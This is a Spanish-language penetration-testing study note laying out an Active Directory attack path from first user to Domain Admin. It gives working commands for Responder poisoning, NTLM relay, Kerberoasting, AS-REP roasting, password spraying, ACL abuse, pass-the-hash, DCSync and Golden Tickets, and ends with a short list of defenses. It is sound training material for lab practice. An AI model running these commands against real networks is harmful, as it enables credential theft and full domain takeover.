---
tags: [pentest, active-directory, windows, kerberos]
created: 2026-12-14
---
# Active Directory - Attack Path completo

> [!abstract] Del primer usuario al Domain Admin, paso a paso
> Solo en laboratorio propio (GOAD, HTB, TryHackMe, Vulnlab) o con autorización.

## Entorno de práctica

- **GOAD** (Game of Active Directory): Vagrant levanta un DC + servidores Windows vulnerables.
- HTB/THM máquinas AD; Vulnlab; labs de AD con Windows Server eval.
- Necesitas: Kali/Parrot, impacket, netexec, BloodHound, hashcat.

## Fase 0 - sin credenciales

```sh
nmap -Pn -p 53,88,135,139,389,445,464,636,3268,5985,3389 -sV DC_IP
```

- **Enumerar usuarios por Kerberos** (no genera logins fallidos como tal):

```sh
kerbrute userenum -d dominio.local --dc DC_IP users.txt
```

- **Sesión nula / invitado**:

```sh
rpcclient -U "" -N DC_IP
rpcclient $> enumdomusers
rpcclient $> enumdomgroups

ldapsearch -x -H ldap://DC_IP -s base namingcontexts
ldapsearch -x -H ldap://DC_IP -b "DC=dominio,DC=local" "(objectClass=user)" sAMAccountName
```

- **LLMNR/NBT-NS poisoning** en redes internas de lab:

```sh
sudo responder -I eth0 -rdwv
# captura NetNTLMv2 en ~/.Responder o en la salida
hashcat -m 5600 netntlmv2.txt rockyou.txt
```

Si SMB signing está deshabilitado: **relay** con `ntlmrelayx.py` (impacket):
```sh
impacket-ntlmrelayx -tf targets.txt -smb2support
```

## Fase 1 - con un usuario válido

```sh
nxc smb DC_IP -u usuario -p 'clave' --shares
nxc smb DC_IP -u usuario -p 'clave' --users
nxc smb DC_IP -u usuario -p 'clave' --groups
nxc smb DC_IP -u usuario -p 'clave' --pass-pol     # política de bloqueo!
nxc ldap DC_IP -u usuario -p 'clave' --bloodhound --collection All --dns DC_IP
```

- Abre BloodHound, importa el ZIP y ejecuta consultas: **Shortest Path to Domain Admins**, **Kerberoastable Users**, **AS-REP Roastable**, **Unconstrained Delegation**, **ACL edges**.

## Fase 2 - obtener más credenciales

### Kerberoasting (cuentas con SPN)

```sh
impacket-GetUserSPNs dominio.local/usuario:'clave' -dc-ip DC_IP -request -outputfile spn.txt
hashcat -m 13100 spn.txt rockyou.txt -r best64.rule
```

### AS-REP Roasting (sin pre-autenticación)

```sh
impacket-GetNPUsers dominio.local/ -dc-ip DC_IP -usersfile users.txt -no-pass -format hashcat -outputfile asrep.txt
hashcat -m 18200 asrep.txt rockyou.txt
```

### Password spraying (ojo al lockout)

```sh
# revisa antes --pass-pol: si threshold = 5, máximo 4 intentos por ventana
nxc smb DC_IP -u users.txt -p 'Verano2026!' --continue-on-success
nxc smb DC_IP -u users.txt -p 'Empresa123!' --continue-on-success
```

Espacia las pasadas más que la ventana de lockout (ej: 31+ minutos).

## Fase 3 - abusar ACLs (BloodHound te marca el borde)

| Edge | Qué significa | Exploit |
|---|---|---|
| ForceChangePassword | Puedes resetear la clave de otro | `net rpc password victima 'Nueva123!' -U dom/user%pass -S DC_IP` |
| GenericAll sobre usuario | Control total | reset password o kerberoast forzado |
| GenericWrite sobre grupo | Añadirte al grupo | `bloodyAD -u user -p pass -d dom --host DC_IP add groupMember "Domain Admins" user` |
| WriteDACL | Darte más permisos | `dacledit.py` / bloodyAD |
| AddMember | Añadirte a grupo | net rpc group addmem |
| GenericAll sobre computer | RBCD / LAPS | `rbcd.py`, leer LAPS |

```sh
pip install bloodyAD
bloodyAD --host DC_IP -d dominio.local -u usuario -p 'clave' get object 'DC=dominio,DC=local' --attr ms-DS-MachineAccountQuota
```

## Fase 4 - movimiento lateral

```sh
# pass-the-hash (con hash NTLM)
nxc smb IP -u usuario -H NTLM_HASH
impacket-wmiexec dominio/usuario@IP -hashes :NTLM_HASH
impacket-psexec dominio/usuario@IP -hashes :NTLM_HASH
evil-winrm -i IP -u usuario -p 'clave'      # si 5985/5986 abiertos
xfreerdp /v:IP /u:usuario /p:'clave'
```

Con admin local en varias máquinas: `nxc smb subnet -u user -H hash --local-auth` para ver dónde eres admin.

## Fase 5 - dominio

- **DCSync** (si tienes Replicating Directory Changes):
```sh
impacket-secretsdump dominio/admin:'pass'@DC_IP -just-dc-ntlm
nxc smb DC_IP -u admin -p 'pass' --ntds
```
- Con el hash de `krbtgt`: **Golden Ticket**
```sh
impacket-ticketer -nthash KRBTGT_HASH -domain-sids SID -domain dominio.local -dc-ip DC_IP golden
export KRB5CCNAME=golden.ccache
impacket-psexec dominio.local/admin@DC.dominio.local -k -no-pass
```

## Herramientas

| Herramienta | Uso |
|---|---|
| impacket (GetUserSPNs, secretsdump, wmiexec...) | Navaja suiza |
| netexec (nxc) | Enumeración y auth masiva |
| BloodHound + SharpHound | Grafos de ataque |
| kerbrute | Enumerar usuarios |
| responder | Poisoning NTLM |
| hashcat | Crackear hashes |
| evil-winrm | Shell WinRM |
| bloodyAD / PowerView | ACLs |

## Defensas

- LAPS y gMSA para cuentas de servicio; contraseñas de 25+ caracteres
- Protected Users y admin tiering (no admins en estaciones)
- Deshabilitar NTLM donde se pueda; SMB signing obligatorio
- Kerberos AES-only; monitorear 4769 con RC4, 4625 en masa, 4768/4769 anómalos, 4720
- krbtgt rotation periódica (2 veces, con cuidado)
- Phishing-resistant MFA (FIDO2) para admins

Ver: [[08-PRIVESC-WINDOWS/Active Directory Privilege Escalation|AD Privilege Escalation]] y [[02-ENUMERATION/LDAP Active Directory Enumeration|LDAP AD Enumeration]].
